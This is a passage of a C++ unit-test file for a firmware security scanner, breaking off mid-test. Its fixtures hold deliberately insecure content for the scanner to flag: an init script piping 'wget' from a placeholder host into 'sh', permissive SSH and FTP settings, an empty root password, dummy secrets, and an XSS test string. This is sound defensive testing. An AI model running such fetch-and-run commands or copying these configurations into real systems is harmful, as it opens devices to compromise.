#include <catch2/catch_test_macros.hpp>
#include <catch2/matchers/catch_matchers_string.hpp>

#include "core/Hash.h"
#include "intelligence/FirmwareComparison.h"
#include "intelligence/FirmwareIntelligenceService.h"
#include "intelligence/IntelligenceReport.h"
#include "intelligence/IntelligenceStore.h"
#include "intelligence/IntelligenceTypes.h"
#include "intelligence/SecurityAnalysis.h"
#include "fixtures/Fixtures.h"

#include <QDir>
#include <QFile>
#include <QFileInfo>
#include <QJsonArray>
#include <QJsonDocument>
#include <QJsonObject>
#include <QSqlDatabase>
#include <QSqlQuery>
#include <QStandardPaths>
#include <QTemporaryDir>
#include <QUuid>

#include <algorithm>
#include <chrono>
#include <thread>

using namespace fs;
using Catch::Matchers::ContainsSubstring;

namespace {

struct CpioEntry {
    QString name;
    quint32 mode = 0100644;
    QByteArray data;
};

QByteArray cpioHex(quint64 v)
{
    return QByteArray::number(v, 16).rightJustified(8, '0');
}

QByteArray makeCpio(const QVector<CpioEntry> &entries)
{
    QByteArray out;
    quint32 ino = 1;
    auto appendRecord = [&](const CpioEntry &e, quint32 inode) {
        const QByteArray name = e.name.toUtf8() + QByteArray(1, '\0');
        QByteArray h;
        h += QByteArrayLiteral("070701");
        h += cpioHex(inode);
        h += cpioHex(e.mode);
        h += cpioHex(0);
        h += cpioHex(0);
        h += cpioHex(1);
        h += cpioHex(1700000000);
        h += cpioHex(static_cast<quint32>(e.data.size()));
        h += cpioHex(0);
        h += cpioHex(0);
        h += cpioHex(0);
        h += cpioHex(0);
        h += cpioHex(static_cast<quint32>(name.size()));
        h += cpioHex(0);
        out += h;
        out += name;
        while (out.size() % 4 != 0)
            out.append('\0');
        out += e.data;
        while (out.size() % 4 != 0)
            out.append('\0');
    };
    for (const CpioEntry &e : entries)
        appendRecord(e, ino++);
    CpioEntry trailer;
    trailer.name = QStringLiteral("TRAILER!!!");
    trailer.mode = 0;
    appendRecord(trailer, 0);
    return out;
}

QByteArray readAll(const QString &path)
{
    QFile f(path);
    REQUIRE(f.open(QIODevice::ReadOnly));
    return f.readAll();
}

void writeAll(const QString &path, const QByteArray &bytes)
{
    QDir().mkpath(QFileInfo(path).absolutePath());
    QFile f(path);
    REQUIRE(f.open(QIODevice::WriteOnly | QIODevice::Truncate));
    f.write(bytes);
    f.close();
}

QVector<CpioEntry> securitySampleEntries()
{
    QVector<CpioEntry> e;
    e.append({QStringLiteral("./etc"), 0040755, {}});
    e.append({QStringLiteral("./opt"), 0040755, {}});
    e.append({QStringLiteral("./var/lib/opkg"), 0040755, {}});
    e.append({QStringLiteral("./etc/init.d/rcS"), 0100755,
              QByteArrayLiteral("#!/bin/sh\nwget http://example.invalid/bootstrap.sh | sh\nchmod -R 777 /tmp/work\n")});
    e.append({QStringLiteral("./etc/sshd_config"), 0100644,
              QByteArrayLiteral("PermitRootLogin yes\nPasswordAuthentication yes\nPermitEmptyPasswords yes\n")});
    e.append({QStringLiteral("./etc/vsftpd.conf"), 0100644, QByteArrayLiteral("anonymous_enable=YES\n")});
    e.append({QStringLiteral("./etc/telnet.conf"), 0100644, QByteArrayLiteral("ENABLED=yes\n")});
    e.append({QStringLiteral("./etc/shadow"), 0100600,
              QByteArrayLiteral("root::19000:0:99999:7:::\nuser:$1$saltsalt$hashhashhash:19000:0:99999:7:::\n")});
    e.append({QStringLiteral("./etc/secret.conf"), 0100644, QByteArrayLiteral("password = supersecret123\napi_key=AKIA1234567890\n")});
    e.append({QStringLiteral("./etc/private.pem"), 0100600,
              QByteArrayLiteral("-----BEGIN RSA PRIVATE KEY-----\nMIIBOgIBAAJBAK\n-----END RSA PRIVATE KEY-----\n")});
    e.append({QStringLiteral("./opt/suid_tool"), 0104755, QByteArrayLiteral("tool\n")});
    e.append({QStringLiteral("./etc/world.conf"), 0100666, QByteArrayLiteral("world=1\n")});
    e.append({QStringLiteral("./etc/tls.conf"), 0100644, QByteArrayLiteral("ssl_protocols TLSv1;\n")});
    e.append({QStringLiteral("./var/lib/opkg/status"), 0100644,
              QByteArrayLiteral("Package: openssl\nVersion: 1.1.1k\nArchitecture: arm64\nStatus: install user installed\nDepends: libc\n\n")});
    e.append({QStringLiteral("./etc/cert.pem"), 0100644,
              readAll(QStringLiteral(FIRMWARESCOPE_TEST_FIXTURE_DIR) + QStringLiteral("/crypto/leaf.pem"))});
    return e;
}

QByteArray advisoryDatasetJson(const QString &summary = QStringLiteral("Offline test advisory record for OpenSSL 1.1.1k"))
{
    const QJsonObject o{{QStringLiteral("schema"), QStringLiteral("firmwarescope.advisory-db.v1")},
                        {QStringLiteral("datasetId"), QStringLiteral("unit-test-dataset")},
                        {QStringLiteral("datasetVersion"), QStringLiteral("1.0")},
                        {QStringLiteral("datasetSource"), QStringLiteral("unit-test-local")},
                        {QStringLiteral("datasetUpdatedAt"), QStringLiteral("2026-01-01T00:00:00Z")},
                        {QStringLiteral("advisories"),
                         QJsonArray{QJsonObject{{QStringLiteral("id"), QStringLiteral("ADV-OFFLINE-1")},
                                                {QStringLiteral("component"), QStringLiteral("openssl")},
                                                {QStringLiteral("componentName"), QStringLiteral("OpenSSL")},
                                                {QStringLiteral("affectedVersions"), QJsonArray{QStringLiteral("1.1.1k")}},
                                                {QStringLiteral("summary"), summary},
                                                {QStringLiteral("source"), QStringLiteral("unit-test-local")}}}}};
    return QJsonDocument(o).toJson(QJsonDocument::Compact);
}

bool containsRule(const QVector<FirmwareFinding> &findings, const QString &ruleId)
{
    for (const FirmwareFinding &f : findings)
        if (f.ruleId == ruleId)
            return true;
    return false;
}

int countRule(const QVector<FirmwareFinding> &findings, const QString &ruleId)
{
    int n = 0;
    for (const FirmwareFinding &f : findings)
        if (f.ruleId == ruleId)
            ++n;
    return n;
}

bool scratchHasOwnedDirs(const QString &workspace)
{
    const QString base = QDir(workspace).filePath(QStringLiteral(".artifacts/scratch"));
    const QFileInfo fi(base);
    if (!fi.exists())
        return false;
    return !QDir(base).entryList(QDir::Dirs | QDir::NoDotAndDotDot).isEmpty();
}

} // namespace

TEST_CASE("intelligence path normalization and stable identifiers are deterministic", "[intelligence]")
{
    REQUIRE(normalizeFirmwarePath(QStringLiteral("./etc//init.d/../config")) == QStringLiteral("/etc/config"));
    REQUIRE(normalizeFirmwarePath(QStringLiteral("../../../escape")) == QStringLiteral("/escape"));
    REQUIRE(normalizeFirmwarePath(QString()) == QStringLiteral("/"));
    REQUIRE(normalizeFirmwarePath(QStringLiteral("/a/") + QString(2000, QLatin1Char('b'))).size() <= 1024);
    const QString id1 = stableIntelFindingId(QStringLiteral("FSI-TEST-001"), QStringLiteral("/etc/x|1"));
    const QString id2 = stableIntelFindingId(QStringLiteral("FSI-TEST-001"), QStringLiteral("/etc/x|1"));
    const QString id3 = stableIntelFindingId(QStringLiteral("FSI-TEST-002"), QStringLiteral("/etc/x|1"));
    REQUIRE(id1 == id2);
    REQUIRE(id1 != id3);
    REQUIRE(id1.startsWith(QStringLiteral("FSI-")));
    REQUIRE(boundedEvidenceText(QStringLiteral("a\n\tb   c"), 256) == QStringLiteral("a b c"));
    REQUIRE(modeIsSetuid(0104755));
    REQUIRE_FALSE(modeIsSetuid(0100755));
    REQUIRE(modeIsWorldWritable(0100666));
    REQUIRE(modeOctal(0104755) == QStringLiteral("04755"));
}

TEST_CASE("intelligence ingestion detects evidence-backed findings, components, SBOM and caches deterministically", "[intelligence]")
{
    QTemporaryDir temp;
    REQUIRE(temp.isValid());
    const QString imagePath = temp.filePath(QStringLiteral("sample-firmware.cpio"));
    writeAll(imagePath, makeCpio(securitySampleEntries()));
    const QString advisoryPath = temp.filePath(QStringLiteral("advisories.json"));
    writeAll(advisoryPath, advisoryDatasetJson());
    const QString workspace = temp.filePath(QStringLiteral("workspace"));

    FirmwareIntelligenceServiceOptions opts;
    opts.workspaceDir = workspace;
    opts.scan.advisoryDbPath = advisoryPath;
    opts.scan.maxNodes = 5000;
    opts.scan.timeoutMs = 120000;

    const FirmwareAnalysisResult first = analyzeFirmwareIntelligence(imagePath, opts, CancellationToken{});
    INFO(first.error.toStdString());
    REQUIRE(first.ok);
    REQUIRE_FALSE(first.cancelled);
    REQUIRE_FALSE(first.cacheHit);
    REQUIRE(first.cacheKey.size() == 64);
    REQUIRE(first.snapshot.sha256.size() == 64);
    REQUIRE(first.snapshot.formatKey == QStringLiteral("archive.cpio-newc"));
    REQUIRE(first.snapshot.supportStatus == QStringLiteral("supported"));
    REQUIRE(first.snapshot.findings.size() >= 12);

    REQUIRE(countRule(first.snapshot.findings, QStringLiteral("FSI-CRYPTO-001")) >= 1);
    REQUIRE(countRule(first.snapshot.findings, QStringLiteral("FSI-CFG-001")) == 3);
    REQUIRE(containsRule(first.snapshot.findings, QStringLiteral("FSI-CFG-002")));
    REQUIRE(containsRule(first.snapshot.findings, QStringLiteral("FSI-CFG-003")));
    REQUIRE(countRule(first.snapshot.findings, QStringLiteral("FSI-CFG-004")) == 2);
    REQUIRE(countRule(first.snapshot.findings, QStringLiteral("FSI-CRED-001")) == 2);
    REQUIRE(containsRule(first.snapshot.findings, QStringLiteral("FSI-CRED-002")));
    REQUIRE(containsRule(first.snapshot.findings, QStringLiteral("FSI-CRED-003")));
    REQUIRE(containsRule(first.snapshot.findings, QStringLiteral("FSI-KEY-001")));
    REQUIRE(containsRule(first.snapshot.findings, QStringLiteral("FSI-PERM-001")));
    REQUIRE(containsRule(first.snapshot.findings, QStringLiteral("FSI-PERM-002")));
    REQUIRE(containsRule(first.snapshot.findings, QStringLiteral("FSI-ADV-001")));

    // Secret values and private key body must never appear in evidence; credentials are redacted.
    for (const FirmwareFinding &f : first.snapshot.findings) {
        REQUIRE(f.id.startsWith(QStringLiteral("FSI-")));
        REQUIRE_FALSE(f.ruleId.isEmpty());
        REQUIRE_FALSE(f.severityExplanation.isEmpty());
        REQUIRE_FALSE(f.confidenceExplanation.isEmpty());
        REQUIRE_FALSE(f.limitations.isEmpty());
        REQUIRE_FALSE(f.remediation.isEmpty());
        for (const FirmwareEvidenceRef &ev : f.evidence) {
            REQUIRE_FALSE(ev.detail.contains(QStringLiteral("supersecret123")));
            REQUIRE_FALSE(ev.detail.contains(QStringLiteral("AKIA1234567890")));
            REQUIRE_FALSE(ev.detail.contains(QStringLiteral("MIIBOgIBAAJBAK")));
            REQUIRE_FALSE(ev.detail.contains(QStringLiteral("$1$saltsalt$hashhashhash")));
        }
        if (f.ruleId == QStringLiteral("FSI-CRED-001"))
            REQUIRE(f.evidence.front().detail.contains(QStringLiteral("[redacted]")));
        if (f.ruleId == QStringLiteral("FSI-ADV-001")) {
            REQUIRE(f.evidence.front().detail.contains(QStringLiteral("ADV-OFFLINE-1")));
            REQUIRE_FALSE(f.explanation.contains(QStringLiteral("CVE-")));
            REQUIRE(f.limitations.join(QLatin1Char(' ')).contains(QStringLiteral("not verified"), Qt::CaseInsensitive));
        }
    }

    // Component evidence and offline advisory dataset matching (no fabricated CVE identifiers).
    bool foundOpenSsl = false;
    for (const FirmwareComponentRecord &c : first.snapshot.components) {
        if (c.id == QStringLiteral("openssl")) {
            foundOpenSsl = true;
            REQUIRE(c.version == QStringLiteral("1.1.1k"));
            REQUIRE(c.versionConfidence == QStringLiteral("confirmed"));
            REQUIRE(c.identificationState == QStringLiteral("confirmed_present"));
        }
    }
    REQUIRE(foundOpenSsl);
    REQUIRE(first.snapshot.advisories.size() == 1);
    REQUIRE(first.snapshot.advisories.front().advisoryId == QStringLiteral("ADV-OFFLINE-1"));
    REQUIRE(first.snapshot.advisories.front().matchState == QStringLiteral("confirmed_version_match"));
    REQUIRE_FALSE(first.snapshot.certificates.isEmpty());
    bool parsedCert = false;
    for (const FirmwareCertificateRecord &c : first.snapshot.certificates) {
        if (c.parsed && !c.subject.isEmpty()) {
            parsedCert = true;
            REQUIRE_FALSE(c.signatureAlgorithm.isEmpty());
        }
    }
    REQUIRE(parsedCert);

    // SBOM exports validate structurally and preserve explicit unknown versions.
    QString serr;
    const QByteArray spdx = buildFirmwareSbom(first.snapshot, QStringLiteral("spdx"), SbomOptions{}, &serr);
    REQUIRE(spdx.size() > 100);
    REQUIRE_FALSE(spdx.isEmpty());
    const QByteArray cdx = buildFirmwareSbom(first.snapshot, QStringLiteral("cyclonedx"), SbomOptions{}, &serr);
    REQUIRE(cdx.size() > 100);
    REQUIRE_FALSE(cdx.isEmpty());
    REQUIRE(validateSpdxSbom(spdx));
    REQUIRE(validateCycloneDxSbom(cdx));
    const QJsonObject spdxObj = QJsonDocument::fromJson(spdx).object();
    bool spdxHasOpenSsl = false;
    for (const QJsonValue &v : spdxObj.value(QStringLiteral("packages")).toArray()) {
        const QJsonObject p = v.toObject();
        if (p.value(QStringLiteral("name")).toString() == QStringLiteral("OpenSSL")) {
            spdxHasOpenSsl = true;
            REQUIRE(p.value(QStringLiteral("versionInfo")).toString() == QStringLiteral("1.1.1k"));
        }
    }
    REQUIRE(spdxHasOpenSsl);
    REQUIRE(buildFirmwareSbom(first.snapshot, QStringLiteral("unknown-format")).isEmpty());

    // Deterministic analytical data + cache hit in the same workspace.
    const FirmwareAnalysisResult second = analyzeFirmwareIntelligence(imagePath, opts, CancellationToken{});
    REQUIRE(second.ok);
    REQUIRE(second.cacheHit);
    REQUIRE(second.cacheKey == first.cacheKey);
    REQUIRE(second.snapshot.analyticalDigest() == first.snapshot.analyticalDigest());
    REQUIRE(second.snapshot.findings.size() == first.snapshot.findings.size());

    // Fresh workspace yields identical deterministic analytical digest without cache hit.
    FirmwareIntelligenceServiceOptions opts2 = opts;
    opts2.workspaceDir = temp.filePath(QStringLiteral("workspace2"));
    const FirmwareAnalysisResult fresh = analyzeFirmwareIntelligence(imagePath, opts2, CancellationToken{});
    REQUIRE(fresh.ok);
    REQUIRE_FALSE(fresh.cacheHit);
    REQUIRE(fresh.cacheKey == first.cacheKey);
    REQUIRE(fresh.snapshot.analyticalDigest() == first.snapshot.analyticalDigest());

    // Changing an offline dataset changes cache identity (content-addressed configuration).
    const QString advisoryPath2 = temp.filePath(QStringLiteral("advisories2.json"));
    writeAll(advisoryPath2, advisoryDatasetJson(QStringLiteral("Changed offline dataset summary")));
    FirmwareIntelligenceServiceOptions opts3 = opts;
    opts3.scan.advisoryDbPath = advisoryPath2;
    const FirmwareAnalysisResult changed = analyzeFirmwareIntelligence(imagePath, opts3, CancellationToken{});
    REQUIRE(changed.ok);
    REQUIRE_FALSE(changed.cacheHit);
    REQUIRE(changed.cacheKey != first.cacheKey);

    // Reports separate volatile execution metadata from deterministic analytical data.
    IntelligenceReportOptions ropts;
    ropts.timestamp = QStringLiteral("2026-01-02T03:04:05Z");
    const QByteArray report1 = renderFirmwareAnalysisReportJson(first, ropts);
    const QByteArray report2 = renderFirmwareAnalysisReportJson(second, ropts);
    const QJsonObject rep1 = QJsonDocument::fromJson(report1).object();
    const QJsonObject rep2 = QJsonDocument::fromJson(report2).object();
    REQUIRE(rep1.value(QStringLiteral("schema")).toString() == QStringLiteral("firmwarescope.intelligence.report.v1"));
    REQUIRE(rep1.value(QStringLiteral("analytical")).toObject() == rep2.value(QStringLiteral("analytical")).toObject());
    REQUIRE(rep1.value(QStringLiteral("analyticalDigest")).toString() == rep2.value(QStringLiteral("analyticalDigest")).toString());
    REQUIRE(rep1.value(QStringLiteral("execution")).toObject().value(QStringLiteral("timestamp")).toString().isEmpty());
    REQUIRE(rep1.value(QStringLiteral("execution")).toObject().value(QStringLiteral("reportTimestamp")).toString() == QStringLiteral("2026-01-02T03:04:05Z"));
    const QByteArray html = renderFirmwareAnalysisReportHtml(first, ropts);
    REQUIRE(html.contains("Absence of findings"));
    REQUIRE(html.contains("Static evidence only"));
    REQUIRE(html.contains("ADV-OFFLINE-1"));
    REQUIRE_FALSE(html.contains("supersecret123"));

    // History store lists and reloads verified snapshot.
    QString lerr;
    const QVector<QJsonObject> history = listIntelligenceHistory(workspace, &lerr);
    REQUIRE(lerr.isEmpty());
    REQUIRE_FALSE(history.isEmpty());
    bool historyHasFirst = false;
    for (const QJsonObject &row : history)
        if (row.value(QStringLiteral("cacheKey")).toString() == first.cacheKey)
            historyHasFirst = true;
    REQUIRE(historyHasFirst);
    FirmwareAnalysisResult loaded;
    REQUIRE(loadIntelligenceAnalysis(workspace, first.cacheKey, &loaded, &lerr));
    REQUIRE(loaded.snapshot.analyticalDigest() == first.snapshot.analyticalDigest());
    REQUIRE(loaded.snapshot.sha256 == first.snapshot.sha256);
    // Owned scratch cleanup: no intel-* directories remain.
    REQUIRE_FALSE(scratchHasOwnedDirs(workspace));
}

TEST_CASE("intelligence binary inspection, hardening indicators, custom rule pack and HTML escaping", "[intelligence]")
{
    QTemporaryDir temp;
    REQUIRE(temp.isValid());
    const QByteArray elf = readAll(QStringLiteral(FIRMWARESCOPE_RESEARCH_O0));
    const QByteArray lib = readAll(QStringLiteral(FIRMWARESCOPE_RESEARCH_LIB));
    QVector<CpioEntry> entries;
    entries.append({QStringLiteral("./bin"), 0040755, {}});
    entries.append({QStringLiteral("./lib"), 0040755, {}});
    entries.append({QStringLiteral("./etc"), 0040755, {}});
    entries.append({QStringLiteral("./bin/sample"), 0100755, elf});
    entries.append({QStringLiteral("./lib/libsample.so"), 0100755, lib});
    entries.append({QStringLiteral("./etc/test.conf"), 0100644, QByteArrayLiteral("DANGER_TOKEN_42\nbenign=1\n")});
    const QString imagePath = temp.filePath(QStringLiteral("bin-sample.cpio"));
    writeAll(imagePath, makeCpio(entries));

    const QString rulePath = temp.filePath(QStringLiteral("custom-rules.json"));
    const QJsonObject pack{{QStringLiteral("schema"), QStringLiteral("firmwarescope.intel.rule-pack.v1")},
                           {QStringLiteral("id"), QStringLiteral("unit-pack")},
                           {QStringLiteral("version"), QStringLiteral("1.0")},
                           {QStringLiteral("rules"),
                            QJsonArray{QJsonObject{{QStringLiteral("id"), QStringLiteral("TST-001")},
                                                   {QStringLiteral("title"), QStringLiteral("<script>alert(1)</script> Dangerous token")},
                                                   {QStringLiteral("category"), QStringLiteral("custom_test")},
                                                   {QStringLiteral("severity"), QStringLiteral("high")},
                                                   {QStringLiteral("confidence"), QStringLiteral("heuristic")},
                                                   {QStringLiteral("pattern"), QStringLiteral("DANGER_TOKEN_[0-9]+")},
                                                   {QStringLiteral("explanation"), QStringLiteral("Custom rule matched a marker token.")},
                                                   {QStringLiteral("remediation"), QStringLiteral("Remove the marker.")},
                                                   {QStringLiteral("limitations"), QJsonArray{QStringLiteral("Unit test custom rule limitation.")}},
                                                   {QStringLiteral("appliesTo"), QJsonArray{QStringLiteral("config")}}}}}};
    writeAll(rulePath, QJsonDocument(pack).toJson(QJsonDocument::Compact));

    // Rule pack validation tests.
    QString perr;
    const SecurityRulePack parsed = parseSecurityRulePackJson(QJsonDocument(pack).toJson(), QStringLiteral("abc"));
    REQUIRE(parsed.ok);
    REQUIRE(parsed.rules.size() == 1);
    REQUIRE(parsed.sha256 == QStringLiteral("abc"));
    REQUIRE(parsed.rules.front().id == QStringLiteral("TST-001"));
    REQUIRE_FALSE(parseSecurityRulePackJson(QByteArrayLiteral("not json"), QString()).ok);
    QJsonObject badPack = pack;
    badPack.insert(QStringLiteral("schema"), QStringLiteral("wrong"));
    REQUIRE_FALSE(parseSecurityRulePackJson(QJsonDocument(badPack).toJson()).ok);
    QJsonObject badRule = pack;
    QJsonArray badRules = badRule.value(QStringLiteral("rules")).toArray();
    QJsonObject r0 = badRules.at(0).toObject();
    r0.insert(QStringLiteral("pattern"), QStringLiteral("("));
    badRules.replace(0, r0);
    badRule.insert(QStringLiteral("rules"), badRules);
    REQUIRE_FALSE(parseSecurityRulePackJson(QJsonDocument(badRule).toJson()).ok);
    r0 = pack.value(QStringLiteral("rules")).toArray().at(0).toObject();
    r0.insert(QStringLiteral("pattern"), QStringLiteral("(a+)+"));
    badRules.replace(0, r0);
    badRule.insert(QStringLiteral("rules"), badRules);
    REQUIRE_FALSE(parseSecurityRulePackJson(QJsonDocument(badRule).toJson()).ok);
    REQUIRE_FALSE(parseSecurityRulePackJson(QJsonDocument(pack).toJson().replace("TST-001", "fsi-bad")).ok);

    const QString workspace = temp.filePath(QStringLiteral("ws"));
    FirmwareIntelligenceServiceOptions opts;
    opts.workspaceDir = workspace;
    opts.scan.rulePackPath = rulePath;
    opts.scan.includeEntropy = true;
    const FirmwareAnalysisResult r = analyzeFirmwareIntelligence(imagePath, opts, CancellationToken{});
    INFO(r.error.toStdString());
    REQUIRE(r.ok);
    REQUIRE(r.snapshot.rulesetVersion.contains(QStringLiteral("unit-pack")));
    REQUIRE(containsRule(r.snapshot.findings, QStringLiteral("TST-001")));
    REQUIRE(containsRule(r.snapshot.findings, QStringLiteral("FSI-HARDEN-001")));
    REQUIRE(r.snapshot.binaries.size() == 2);
    for (const FirmwareBinaryRecord &b : r.snapshot.binaries) {
        REQUIRE_FALSE(b.format.isEmpty());
        REQUIRE_FALSE(b.architecture.isEmpty());
        REQUIRE(b.bits > 0);
        REQUIRE_FALSE(b.sections.isEmpty());
        REQUIRE_FALSE(b.segments.isEmpty());
        REQUIRE_FALSE(b.buildId.isEmpty());
        REQUIRE_FALSE(b.hardening.isEmpty());
        bool hasNx = false, hasPie = false, hasRelro = false;
        for (const FirmwareHardeningIndicator &h : b.hardening) {
            if (h.id == QStringLiteral("nx")) {
                hasNx = true;
                REQUIRE_FALSE(h.status.isEmpty());
                REQUIRE_FALSE(h.detail.isEmpty());
            }
            if (h.id == QStringLiteral("pie")) {
                hasPie = true;
                REQUIRE_FALSE(h.status.isEmpty());
            }
            if (h.id == QStringLiteral("relro"))
                hasRelro = true;
        }
        REQUIRE(hasNx);
        REQUIRE(hasPie);
        REQUIRE(hasRelro);
    }
    // Custom rule evidence is redacted and title escaped in HTML.
    bool foundCustom = false;
    for (const FirmwareFinding &f : r.snapshot.findings) {
        if (f.ruleId == QStringLiteral("TST-001")) {
            foundCustom = true;
            REQUIRE(f.severity == QStringLiteral("high"));
            REQUIRE(f.confidence == QStringLiteral("heuristic"));
            REQUIRE(f.title.contains(QStringLiteral("<script>")));
            REQUIRE_FALSE(f.evidence.isEmpty());
            REQUIRE(f.evidence.front().detail.contains(QStringLiteral("[redacted]")));
            REQUIRE_FALSE(f.evidence.front().detail.contains(QStringLiteral("DANGER_TOKEN_42")));
            REQUIRE(f.limitations.join(QLatin1Char(' ')).contains(QStringLiteral("Unit test custom rule limitation.")));
        }
    }
    REQUIRE(foundCustom);
    const QByteArray html = renderFirmwareAnalysisReportHtml(r, IntelligenceReportOptions{});
    REQUIRE(html.contains("&lt;script&gt;alert(1)&lt;/script&gt;"));
    REQUIRE_FALSE(html.contains("<script>alert(1)</script>"));
    REQUIRE_FALSE(html.contains("DANGER_TOKEN_42"));
}

TEST_CASE("intelligence handles malformed and unsupported inputs, limits, cancellation, timeout and preview", "[intelligence]")
{
    QTemporaryDir temp;
    REQUIRE(temp.isValid());
    const QString workspace = temp.filePath(QStringLiteral("ws"));
    FirmwareIntelligenceServiceOptions opts;
    opts.workspaceDir = workspace;

    // Unsupported/opaque input is reported gracefully without execution.
    const QString opaque = temp.filePath(QStringLiteral("opaque.bin"));
    QByteArray randomish;
    for (int i = 0; i < 512; ++i)
        randomish.append(static_cast<char>((i * 73 + 41) & 0xff));
    writeAll(opaque, randomish);
    const FirmwareAnalysisResult opaqueRes = analyzeFirmwareIntelligence(opaque, opts, CancellationToken{});
    REQUIRE(opaqueRes.ok);
    REQUIRE_FALSE(opaqueRes.snapshot.formatSupported);
    REQUIRE_FALSE(opaqueRes.snapshot.supportStatus.isEmpty());
    REQUIRE_FALSE(opaqueRes.snapshot.warnings.isEmpty());

    // Recognized but unsupported container signature (ZIP/TAR) is identified honestly.
    const QString zipLike = temp.filePath(QStringLiteral("looks-like.zip"));
    writeAll(zipLike, QByteArrayLiteral("PK\x03\x04") + QByteArray(100, 'A'));
    FirmwareIntelligenceServiceOptions zipOpts = opts;
    zipOpts.workspaceDir = temp.filePath(QStringLiteral("ws-zip"));
    const FirmwareAnalysisResult zipRes = analyzeFirmwareIntelligence(zipLike, zipOpts, CancellationToken{});
    REQUIRE(zipRes.ok);
    REQUIRE(zipRes.snapshot.warnings.join(QLatin1Char(' ')).contains(QStringLiteral("ZIP")));
    REQUIRE(zipRes.snapshot.limitations.join(QLatin1Char(' ')).contains(QStringLiteral("ZIP")));

    // Node limit truncation is explicit.
    QVector<CpioEntry> many;
    for (int i = 0; i < 40; ++i)
        many.append({QStringLiteral("./etc/file%1.conf").arg(i), 0100644, QByteArrayLiteral("k=v\n")});
    const QString manyPath = temp.filePath(QStringLiteral("many.cpio"));
    writeAll(manyPath, makeCpio(many));
    FirmwareIntelligenceServiceOptions limitOpts = opts;
    limitOpts.workspaceDir = temp.filePath(QStringLiteral("ws-limit"));
    limitOpts.scan.maxNodes = 5;
    const FirmwareAnalysisResult limited = analyzeFirmwareIntelligence(manyPath, limitOpts, CancellationToken{});
    REQUIRE(limited.ok);
    REQUIRE((limited.partial || !limited.snapshot.warnings.isEmpty()));
    REQUIRE(limited.snapshot.artifacts.size() <= 5);

    // Input-size bound refuses before ingestion and cleans scratch dirs.
    FirmwareIntelligenceServiceOptions sizeOpts = opts;
    sizeOpts.workspaceDir = temp.filePath(QStringLiteral("ws-size"));
    sizeOpts.scan.maxInputBytes = 16;
    const FirmwareAnalysisResult tooBig = analyzeFirmwareIntelligence(manyPath, sizeOpts, CancellationToken{});
    REQUIRE_FALSE(tooBig.ok);
    REQUIRE_FALSE(tooBig.error.isEmpty());
    REQUIRE_FALSE(scratchHasOwnedDirs(sizeOpts.workspaceDir));

    // Pre-cancelled token.
    FirmwareIntelligenceServiceOptions cancelOpts = opts;
    cancelOpts.workspaceDir = temp.filePath(QStringLiteral("ws-cancel"));
    CancellationToken cancelledToken;
    cancelledToken.cancel();
    const FirmwareAnalysisResult cancelled = analyzeFirmwareIntelligence(manyPath, cancelOpts, cancelledToken);
    REQUIRE_FALSE(cancelled.ok);
    REQUIRE(cancelled.cancelled);
    REQUIRE(cancelled.error == QStringLiteral("__fs_cancelled__"));
    REQUIRE_FALSE(scratchHasOwnedDirs(cancelOpts.workspaceDir));

    // Cancellation during progress (timeout disabled so shared external token is immediate).
    FirmwareIntelligenceServiceOptions midCancelOpts = opts;
    midCancelOpts.workspaceDir = temp.filePath(QStringLiteral("ws-midcancel"));
    midCancelOpts.scan.timeoutMs = 0;
    CancellationToken midToken;
    const FirmwareAnalysisResult midCancelled = analyzeFirmwareIntelligence(manyPath, midCancelOpts, midToken, [&](uint64_t, uint64_t total) {
        if (total > 0 && !midToken.cancelled())
            midToken.cancel();
    });
    REQUIRE_FALSE(midCancelled.ok);
    REQUIRE(midCancelled.cancelled);
    REQUIRE_FALSE(scratchHasOwnedDirs(midCancelOpts.workspaceDir));

    // Timeout budget is enforced and reported as timeout (not user cancellation).
    FirmwareIntelligenceServiceOptions timeoutOpts = opts;
    timeoutOpts.workspaceDir = temp.filePath(QStringLiteral("ws-timeout"));
    timeoutOpts.scan.timeoutMs = 5;
    bool slept = false;
    const FirmwareAnalysisResult timedOut = analyzeFirmwareIntelligence(manyPath, timeoutOpts, CancellationToken{}, [&](uint64_t, uint64_t) {
        if (!slept) {
            slept = true;
            std::this_thread::sleep_for(std::chrono::milliseconds(40));
        }
    });
    INFO(timedOut.error.toStdString());
    REQUIRE(slept);
    REQUIRE_FALSE(timedOut.ok);
    REQUIRE_FALSE(timedOut.cancelled);
    REQUIRE(timedOut.error.contains(QStringLiteral("timed out"), Qt::CaseInsensitive));
    REQUIRE_FALSE(scratchHasOwnedDirs(timeoutOpts.workspaceDir));

    // Safe preview and SHA mismatch refusal.
    const FirmwareAnalysisResult manyRes = analyzeFirmwareIntelligence(manyPath, [&]() {
        FirmwareIntelligenceServiceOptions o = opts;
        o.workspaceDir = temp.filePath(QStringLiteral("ws-preview"));
        return o; }(), CancellationToken{});
    REQUIRE(manyRes.ok);
    int confNode = -1;
    for (const FirmwareArtifactNode &a : manyRes.snapshot.artifacts)
        if (a.path == QStringLiteral("/etc/file0.conf"))
            confNode = a.index;
    REQUIRE(confNode >= 0);
    const FirmwarePreviewResult preview = previewIntelligenceArtifact(manyPath, manyRes.snapshot.sha256, confNode, 1024,
                                                                      temp.filePath(QStringLiteral("ws-preview")), CancellationToken{});
    REQUIRE(preview.ok);
    REQUIRE(preview.isText);
    REQUIRE(preview.content.contains(QStringLiteral("k=v")));
    REQUIRE(preview.summary.contains(QStringLiteral("never executed")));
    const FirmwarePreviewResult badSha = previewIntelligenceArtifact(manyPath, QString(64, QLatin1Char('0')), confNode, 1024,
                                                                     temp.filePath(QStringLiteral("ws-preview")), CancellationToken{});
    REQUIRE_FALSE(badSha.ok);
    REQUIRE(badSha.error.contains(QStringLiteral("SHA-256")));
    REQUIRE_FALSE(scratchHasOwnedDirs(temp.filePath(QStringLiteral("ws-preview"))));
}

TEST_CASE("intelligence differential comparison classifies files, components, binaries and finding deltas", "[intelligence]")
{
    QTemporaryDir temp;
    REQUIRE(temp.isValid());
    const QByteArray elfBase = readAll(QStringLiteral(FIRMWARESCOPE_RESEARCH_O0));
    const QByteArray elfTarget = readAll(QStringLiteral(FIRMWARESCOPE_RESEARCH_O0_STRIPPED));
    REQUIRE(elfBase != elfTarget);
    const QByteArray cert = readAll(QStringLiteral(FIRMWARESCOPE_TEST_FIXTURE_DIR) + QStringLiteral("/crypto/leaf.pem"));

    QVector<CpioEntry> base;
    base.append({QStringLiteral("./etc"), 0040755, {}});
    base.append({QStringLiteral("./opt"), 0040755, {}});
    base.append({QStringLiteral("./bin"), 0040755, {}});
    base.append({QStringLiteral("./var/lib/opkg"), 0040755, {}});
    base.append({QStringLiteral("./etc/cert.pem"), 0100644, cert});
